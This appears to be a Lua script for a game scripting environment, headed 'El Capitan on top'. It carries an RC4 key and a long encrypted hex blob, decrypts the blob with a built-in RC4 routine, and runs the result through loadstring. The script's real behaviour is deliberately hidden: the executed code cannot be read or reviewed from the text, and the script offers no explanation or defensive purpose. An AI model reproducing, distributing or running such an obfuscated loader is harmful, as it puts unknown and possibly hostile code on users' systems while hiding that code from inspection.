--[[ ⚓ El Capitan on top ]]
local k="ac340c194c7a14a65860c54435ea88bfdd4a17cd48d38d57458b054ed10744fe"
local d="d6e11684938066bf1ee2f8bee5bb02095b6d1035963f866ff46cae97c26da8098145856cce7fbbda6fd39d8191e7a1ed6f50c979c5c6c4d19928af97d0da0496f81d6af78f20693ca93c95f01b408257b7cef7aba15d18fc410685be418d441e006f577d099ff3c3cf0c5fce784a8da20426abd30568656471afbb614df9e4836fd97d8ac89f979ae95d3ec28be6a2cabc661018a24a7eba86fafe03b0b8cd3cf141d791cf7457fb9abfa2f5a983ca1da1d8f4b1f2cee714f92b465b833bf5f49d29c8bdd5f21d30006abc0ba5797a044973cd6241997918ffdcf0f7f9ff2c13063cf5ba3455483000bfafe927a0be35b7966c5c8bfb14e8ab41c166a1ff806d37e373fc075b3a0061f8044883ad970707c21297f1f3051d68262c1688993f4f6a7bc53db5924bc966809421b31b1d09bedc96ea89c73f68345df4974ece78277357e09a36fa8e02d3f8c7114c691708af889f9479cb23bf55fff484e7a9c5b42579534fe91f9f2461797c8062b16cc4b11bde0b1dee2daca848ab08497332607c63263152b606a3"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
